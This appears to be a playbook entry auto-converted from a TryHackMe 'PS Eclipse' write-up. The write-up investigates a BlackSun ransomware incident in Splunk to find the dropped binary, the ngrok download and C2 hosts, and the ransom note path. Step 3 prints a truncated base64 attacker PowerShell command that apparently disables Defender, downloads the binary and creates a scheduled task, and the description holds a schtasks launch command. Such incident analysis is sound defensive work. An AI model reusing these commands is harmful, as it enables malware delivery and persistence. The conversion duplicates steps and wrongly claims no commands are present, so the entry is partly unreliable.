---
id: challenge-ps-eclipse-574bc5
name: PS Eclipse
description: Armed with above information, we know that: It's running as SYSTEM user, aka NT Authority\SYSTEM. Answer: NT Authority\SYSTEM;"C:\\Windows\\system32\\schtasks.exe" /Run /TN "OUTSTANDING_GUTTER.exe"
category: web
triggers: [ps eclipse, general, tryhackme, eclipse]
tools: [wget, file]
artifacts: [.txt]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: siunam321-ctf-writeups-3006e33bacf8
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# PS Eclipse

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `siunam321-ctf-writeups-3006e33bacf8.json` (`TECH-C65D5F96FE2D26B1`)
**Source validation:** `imported`

## When to use

- PS Eclipse
- general
- TryHackMe

## Steps

### 1. Question 1 - A suspicious binary was downloaded to the endpoint. What was the name of the binary?

When we reach to the Splunk home page, we can use Search & Reporting to investigate the incident: Now, we can use * (wildcard) to search every single event logs, and set the timeline to All time: Let's search for a binary! Query: In this query, we want to find something that is an exe executable, then find all the unique results and only show the Image table. Hmm... The OUTSTANDING_GUTTER.exe looks sussy, as it's in the Temp directory. Answer: OUTSTANDING_GUTTER.exe

**Expected:** *.exe | dedup Image | table Image

### 2. Question 2 - What is the address the binary was downloaded from? Add http:// to your answer & defang the URL.

Next, we can try to search HTTP requests and responses: Query: Nothing... Maybe the adversary is using PowerShell to transfer the suspicious binary? Query: That big blob of base64 encoded string looks very sus! Let's click on that result! We can decode that via base64 -d: Found it! Answer: http://886e-181-215-214-32.ngrok.io Documented artifact: tag=web

**Expected:** powershell.exe | dedup CommandLine | table CommandLine

### 3. Question 2 - What is the address the binary was downloaded from? Add http:// to your answer & defang the URL. (command 2)

Next, we can try to search HTTP requests and responses: Query: Nothing... Maybe the adversary is using PowerShell to transfer the suspicious binary? Query: That big blob of base64 encoded string looks very sus! Let's click on that result! We can decode that via base64 -d: Found it! Answer: http://886e-181-215-214-32.ngrok.io Documented artifact: ┌──(root🌸siunam)-[~/ctf/thm/ctf/PS-Eclipse] └─# echo "UwBlAHQALQBNAHAAUAByAGUAZgBlAHIAZQBuAGMAZQAgAC0ARABpAHMAYQBiAGwAZQBSAGUAYQBsAHQAaQBtAGUATQBvAG4AaQB0AG8AcgBpAG4AZwAgACQAdAByAHUAZQA7AHcAZwBlAHQAIABoAHQAdABwADoALwAvADgAOAA2AGUALQAxADgAMQAtADIAMQA1AC0AMgAxADQALQAzADIALgBuAGcAcgBvAGsALgBpAG8ALwBPAFUAVABTAFQAQQBOAEQASQBOAEcAXwBHAFUAVABUAEUAUgAuAGUAeABlACAALQBPAHUAdABGAGkAbABlACAAQwA6AFwAVwBpAG4AZABvAHcAcwBcAFQAZQBtAHAAXABPAFUAVABTAFQAQQBOAEQASQBOAEcAXwBHAFUAVABUAEUAUgAuAGUAeABlADsAUwBDAEgAVABBAFMASwBTACAALwBDAHIAZQBhAHQAZQAgAC8AVABOACAAIgBPAFUAVABTAFQAQQBOAEQASQBOAEcAXwBHAFUAVABUAEUAUgAuAGUAeABlACIAIAAvAFQAUgAgACIAQwA6AFwAVwBpAG4AZABvAHcAcwBcAF

**Expected:** powershell.exe | dedup CommandLine | table CommandLine

### 4. Question 6 - The suspicious binary connected to a remote server. What address did it connect to? Add http:// to your answer & defang the URL.

Now, we can try to find a DNS query: Found it! Answer: hxxp[://]9030-181-215-214-32[.]ngrok[.]io

**Expected:** OUTSTANDING_GUTTER.exe | dedup QueryName | table QueryName

### 5. Question 7 - A PowerShell script was downloaded to the same location as the suspicious binary. What was the name of the file?

In here, we can just query all .ps1(PowerShell script file): Answer: script.ps1

**Expected:** *.ps1

### 6. Question 9 - A ransomware note was saved to disk, which can serve as an IOC. What is the full path to which the ransom note was saved?

Again, we can just search any .txt file: Answer: C:\Users\keegan\Downloads\vasg6b0wmw029hd\BlackSun_README.txt

**Expected:** *.txt

_No executable command or code block was present in the source._

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
